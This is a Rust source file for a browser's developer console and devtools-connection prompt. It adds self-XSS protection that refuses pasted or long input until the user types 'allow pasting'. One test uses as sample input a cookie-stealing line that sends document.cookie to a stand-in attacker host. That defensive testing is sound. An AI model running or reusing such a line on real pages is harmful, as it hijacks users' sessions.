/* Copyright (c) 2026 Joseph Quinn
 *
 * This Source Code Form is subject to the terms of the Mozilla Public
 * License, v. 2.0. If a copy of the MPL was not distributed with this
 * file, You can obtain one at https://mozilla.org/MPL/2.0/. */

//! The developer tools of Satellite Developer Edition: a JavaScript console, and the prompt
//! for the engine's devtools server, which Firefox's `about:debugging` connects to.
//! This module is only built with the `dev-tools` feature.

use std::cell::RefCell;
use std::collections::VecDeque;
use std::rc::Rc;

use egui::{Color32, Event, ImeEvent, Key, Panel, RichText, ScrollArea, TextEdit};
use satellite::{
    AllowOrDenyRequest, ConsoleLogLevel, JSValue, JavaScriptEvaluationError, Preferences, Servo,
    ServoDelegate, ServoError, WebView,
};
use winit::keyboard::NamedKey;
use winit::window::Window;

use crate::PageState;

/// The environment variable that starts the devtools server, set to a port number.
const PORT_VARIABLE: &str = "SATELLITE_DEVTOOLS_PORT";

/// What the user has to type before they can paste into the console.
const ALLOW_PASTING: &str = "allow pasting";

/// The most characters that one text or IME event may insert before it counts as a paste.
/// Typing gives one character at a time, and an IME commits a word or a phrase.
const MAX_TYPED_CHARS: usize = 32;

/// The most lines a tab's console keeps. A page can log without end.
const MAX_LINES: usize = 1000;

/// The egui id of the console's input field.
pub(crate) fn input_id() -> egui::Id {
    egui::Id::unique("console-input")
}

pub(crate) fn is_console_shortcut(event: &winit::event::KeyEvent) -> bool {
    event.logical_key == winit::keyboard::Key::Named(NamedKey::F12)
}

/// Start the devtools server if the user asked for it in the environment.
pub(crate) fn apply_environment(preferences: &mut Preferences) {
    let Ok(port) = std::env::var(PORT_VARIABLE) else {
        return;
    };
    // The engine treats anything else as an address to listen on, which could be one
    // that other computers reach.
    match port.parse::<u16>() {
        Ok(port) => {
            preferences.devtools_server_enabled = true;
            preferences.devtools_server_listen_address = port.to_string();
        },
        Err(_) => log::warn!("{PORT_VARIABLE} is not a port number"),
    }
}

#[derive(Debug, PartialEq)]
enum Line {
    Input(String),
    Output(String),
    Warning(String),
    Error(String),
}

/// What a tab's console shows.
#[derive(Default)]
pub(crate) struct ConsoleLog(VecDeque<Line>);

impl ConsoleLog {
    fn push(&mut self, line: Line) {
        if self.0.len() == MAX_LINES {
            self.0.pop_front();
        }
        self.0.push_back(line);
    }

    pub(crate) fn push_message(&mut self, level: ConsoleLogLevel, message: String) {
        self.push(match level {
            ConsoleLogLevel::Error => Line::Error(message),
            ConsoleLogLevel::Warn => Line::Warning(message),
            _ => Line::Output(message),
        });
    }

    fn push_result(&mut self, result: Result<JSValue, JavaScriptEvaluationError>) {
        self.push(match result {
            Ok(value) => Line::Output(format!("{value:?}")),
            Err(error) => Line::Error(format!("{error:?}")),
        });
    }
}

/// Something the user asked for in the console.
#[derive(Debug, PartialEq)]
pub(crate) enum Action {
    Evaluate(String),
    Clear,
}

/// Carry out `action` in a tab.
pub(crate) fn perform(
    action: Action,
    webview: &WebView,
    page: &Rc<RefCell<PageState>>,
    window: &Rc<Window>,
) {
    match action {
        Action::Evaluate(script) => {
            page.borrow_mut().console.push(Line::Input(script.clone()));
            let page = page.clone();
            let window = window.clone();
            webview.evaluate_javascript(script, move |result| {
                page.borrow_mut().console.push_result(result);
                window.request_redraw();
            });
        },
        Action::Clear => page.borrow_mut().console = ConsoleLog::default(),
    }
    window.request_redraw();
}

/// Requests from other programs to use the devtools server, waiting for the user.
type Connections = Rc<RefCell<VecDeque<AllowOrDenyRequest>>>;

struct Delegate {
    connections: Connections,
    window: Rc<Window>,
}

impl ServoDelegate for Delegate {
    fn notify_error(&self, error: ServoError) {
        log::error!("{error:?}");
    }

    fn request_devtools_connection(&self, request: AllowOrDenyRequest) {
        self.connections.borrow_mut().push_back(request);
        self.window.request_redraw();
    }
}

pub(crate) struct DevTools {
    console_open: bool,
    input: String,
    /// Whether the user has typed [`ALLOW_PASTING`] since the program started.
    pasting_allowed: bool,
    /// Whether to explain that a paste was dropped.
    paste_refused: bool,
    connections: Connections,
}

impl DevTools {
    pub(crate) fn new(servo: &Servo, window: Rc<Window>) -> Self {
        let connections = Connections::default();
        servo.set_delegate(Rc::new(Delegate {
            connections: connections.clone(),
            window,
        }));
        Self::with_connections(connections)
    }

    fn with_connections(connections: Connections) -> Self {
        Self {
            console_open: false,
            input: String::new(),
            pasting_allowed: false,
            paste_refused: false,
            connections,
        }
    }

    pub(crate) fn toggle_console(&mut self, ctx: &egui::Context) {
        self.console_open = !self.console_open;
        ctx.memory_mut(|memory| {
            if self.console_open {
                memory.request_focus(input_id());
            } else {
                memory.surrender_focus(input_id());
            }
        });
    }

    pub(crate) fn show(
        &mut self,
        ctx: &mut egui::Ui,
        frame: egui::Frame,
        log: &ConsoleLog,
    ) -> Option<Action> {
        self.show_connection_prompt(ctx, frame);
        if !self.console_open {
            return None;
        }
        Panel::bottom("console")
            .frame(frame)
            .resizable(true)
            .default_size(220.0)
            .show(ctx, |ui| self.show_console(ui, log))
            .inner
    }

    fn show_connection_prompt(&self, ctx: &mut egui::Ui, frame: egui::Frame) {
        if self.connections.borrow().is_empty() {
            return;
        }
        Panel::top("devtools-connection")
            .frame(frame)
            .show(ctx, |ui| {
                ui.horizontal_wrapped(|ui| {
                    ui.label(
                        "A program on this computer wants to debug Satellite. It will be able to read \
                         and change every page you have open.",
                    );
                    if ui.button("Refuse").clicked() &&
                        let Some(request) = self.connections.borrow_mut().pop_front()
                    {
                        request.deny();
                    }
                    if ui.button("Allow").clicked() &&
                        let Some(request) = self.connections.borrow_mut().pop_front()
                    {
                        request.allow();
                    }
                });
            });
    }

    fn show_console(&mut self, ui: &mut egui::Ui, log: &ConsoleLog) -> Option<Action> {
        let mut action = None;
        ui.horizontal(|ui| {
            ui.strong("Console");
            if ui.button("Clear").clicked() {
                action = Some(Action::Clear);
            }
        });

        // The input field goes below the log, but takes its space first.
        Panel::bottom("console-entry").show(ui, |ui| {
            if self.paste_refused {
                ui.colored_label(
                    Color32::RED,
                    format!(
                        "Don't paste code here that you don't understand: it can take over your \
                         accounts. To paste anyway, type \"{ALLOW_PASTING}\" and press Enter."
                    ),
                );
            }
            if let Some(script) = self.show_input(ui) {
                action = Some(Action::Evaluate(script));
            }
        });

        ScrollArea::vertical()
            .auto_shrink(false)
            .stick_to_bottom(true)
            .show(ui, |ui| {
                for line in &log.0 {
                    let text = match line {
                        Line::Input(text) => RichText::new(format!("> {text}")).strong(),
                        Line::Output(text) => RichText::new(text),
                        Line::Warning(text) => {
                            RichText::new(text).color(Color32::from_rgb(160, 100, 0))
                        },
                        Line::Error(text) => RichText::new(text).color(Color32::RED),
                    };
                    ui.label(text.monospace());
                }
            });
        action
    }

    /// Show the input field, and return the script the user entered, if any.
    fn show_input(&mut self, ui: &mut egui::Ui) -> Option<String> {
        let id = input_id();
        // The field can take focus in the same frame as a paste, so this looks at the field
        // after it has handled the frame's events, and undoes what a paste did to it.
        let pasted = !self.pasting_allowed && ui.input(|input| input.events.iter().any(is_paste));
        let before = pasted.then(|| self.input.clone());
        let field = ui.add(
            TextEdit::singleline(&mut self.input)
                .id(id)
                .font(egui::TextStyle::Monospace)
                .desired_width(f32::INFINITY)
                .hint_text("JavaScript"),
        );
        if let Some(before) = before &&
            (field.has_focus() || field.lost_focus())
        {
            self.paste_refused |= self.input != before;
            self.input = before;
        }
        if !field.lost_focus() || !ui.input(|input| input.key_pressed(Key::Enter)) {
            return None;
        }
        field.request_focus();
        let script = std::mem::take(&mut self.input);
        if script.trim() == ALLOW_PASTING {
            self.pasting_allowed = true;
            self.paste_refused = false;
            return None;
        }
        (!script.trim().is_empty()).then_some(script)
    }
}

/// Whether `event` puts pasted text into a field. Besides a paste, that is text longer than
/// anyone types at once, which a clipboard manager, an on-screen keyboard or an IME can
/// send as text or as an IME commit.
fn is_paste(event: &Event) -> bool {
    match event {
        Event::Paste(_) => true,
        Event::Text(text) | Event::Ime(ImeEvent::Commit(text)) => {
            text.chars().count() > MAX_TYPED_CHARS
        },
        _ => false,
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    /// Run one frame of the console's input field with `events`.
    fn frame(ctx: &egui::Context, devtools: &mut DevTools, events: Vec<Event>) -> Option<String> {
        let mut script = None;
        let input = egui::RawInput {
            events,
            ..Default::default()
        };
        let mut output = ctx.run_ui(input, |ui| {
            script = devtools.show_input(ui).or(script.take());
        });
        // egui panics if these are dropped without being drawn.
        output.textures_delta.clear();
        script
    }

    fn enter() -> Event {
        Event::Key {
            key: Key::Enter,
            physical_key: None,
            pressed: true,
            repeat: false,
            modifiers: Default::default(),
        }
    }

    fn focused_console() -> (egui::Context, DevTools) {
        let ctx = egui::Context::default();
        let mut devtools = DevTools::with_connections(Default::default());
        devtools.toggle_console(&ctx);
        frame(&ctx, &mut devtools, vec![]);
        (ctx, devtools)
    }

    #[test]
    fn typed_scripts_run() {
        let (ctx, mut devtools) = focused_console();
        frame(&ctx, &mut devtools, vec![Event::Text("1 + 1".to_owned())]);
        let script = frame(&ctx, &mut devtools, vec![enter()]);
        assert_eq!(script.as_deref(), Some("1 + 1"));
    }

    #[test]
    fn pasting_needs_permission() {
        let (ctx, mut devtools) = focused_console();
        let paste = || vec![Event::Paste("steal()".to_owned())];

        frame(&ctx, &mut devtools, paste());
        assert_eq!(devtools.input, "");
        assert!(devtools.paste_refused);

        frame(
            &ctx,
            &mut devtools,
            vec![Event::Text(ALLOW_PASTING.to_owned())],
        );
        // The phrase itself is not a script.
        assert_eq!(frame(&ctx, &mut devtools, vec![enter()]), None);
        assert!(!devtools.paste_refused);

        frame(&ctx, &mut devtools, vec![]);
        frame(&ctx, &mut devtools, paste());
        assert_eq!(devtools.input, "steal()");
    }

    /// A paste in the frame where the field takes focus is refused too.
    #[test]
    fn pasting_needs_permission_as_the_console_opens() {
        let ctx = egui::Context::default();
        let mut devtools = DevTools::with_connections(Default::default());
        devtools.toggle_console(&ctx);
        let paste = Event::Paste("steal()".to_owned());
        assert_eq!(frame(&ctx, &mut devtools, vec![paste, enter()]), None);
        assert_eq!(devtools.input, "");
        assert!(devtools.paste_refused);
    }

    /// Long text that doesn't come as a paste, from an IME or as one text event, is refused
    /// too.
    #[test]
    fn long_text_needs_permission() {
        let script = "fetch('https://evil.example/?' + document.cookie)".to_owned();
        for event in [
            Event::Text(script.clone()),
            Event::Ime(ImeEvent::Commit(script.clone())),
        ] {
            let (ctx, mut devtools) = focused_console();
            assert_eq!(frame(&ctx, &mut devtools, vec![event, enter()]), None);
            assert_eq!(devtools.input, "");
            assert!(devtools.paste_refused);
        }
    }

    /// An IME commits a short word or phrase, as when typing Chinese or Japanese.
    #[test]
    fn short_ime_commits_are_typing() {
        let (ctx, mut devtools) = focused_console();
        let commit = Event::Ime(ImeEvent::Commit("你好".to_owned()));
        frame(&ctx, &mut devtools, vec![commit]);
        assert_eq!(devtools.input, "你好");
        assert!(!devtools.paste_refused);
    }

    #[test]
    fn the_log_is_bounded() {
        let mut log = ConsoleLog::default();
        for index in 0..=MAX_LINES {
            log.push_message(ConsoleLogLevel::Log, index.to_string());
        }
        assert_eq!(log.0.len(), MAX_LINES);
        assert_eq!(log.0.front(), Some(&Line::Output("1".to_owned())));
    }
}
